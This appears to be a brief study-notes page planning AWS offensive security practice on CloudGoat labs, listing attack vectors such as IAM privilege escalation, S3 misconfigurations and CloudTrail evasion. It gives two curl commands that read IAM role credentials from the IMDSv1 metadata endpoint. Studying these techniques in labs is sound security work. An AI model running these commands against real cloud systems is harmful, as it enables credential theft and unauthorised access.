[← Dashboard](../../dashboard/index.md) | [📂 Phase Folder](../) | [📘 Style Guide](../../templates/DOCS-STYLE-GUIDE.md)

# ☁️ AWS Offensive Security & Exploitation

> **Phase:** [Phase E — Cloud Offensive Security](../) | **Tags:** `#cloud` `#aws` `#iam` `#s3` `#pacu`  
> **Target:** CloudGoat Labs & AWS Misconfigurations | **Status:** ⏳ Upcoming

---

## 📑 Core Attack Vectors in AWS
- [ ] 1. IAM Privilege Escalation (21 Known Techniques: `iam:CreatePolicyVersion`, `iam:PassRole`)
- [ ] 2. S3 Bucket Misconfigurations (Public Read/Write, ACL abuse)
- [ ] 3. SSRF to EC2 Instance Metadata Service (IMDSv1 vs IMDSv2 token theft)
- [ ] 4. Lambda Function Injections & Secrets Extraction
- [ ] 5. CloudTrail Evasion & Lateral Movement

---

## 💻 IMDSv1 Credential Extraction
```bash
# IMDSv1
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<RoleName>
```
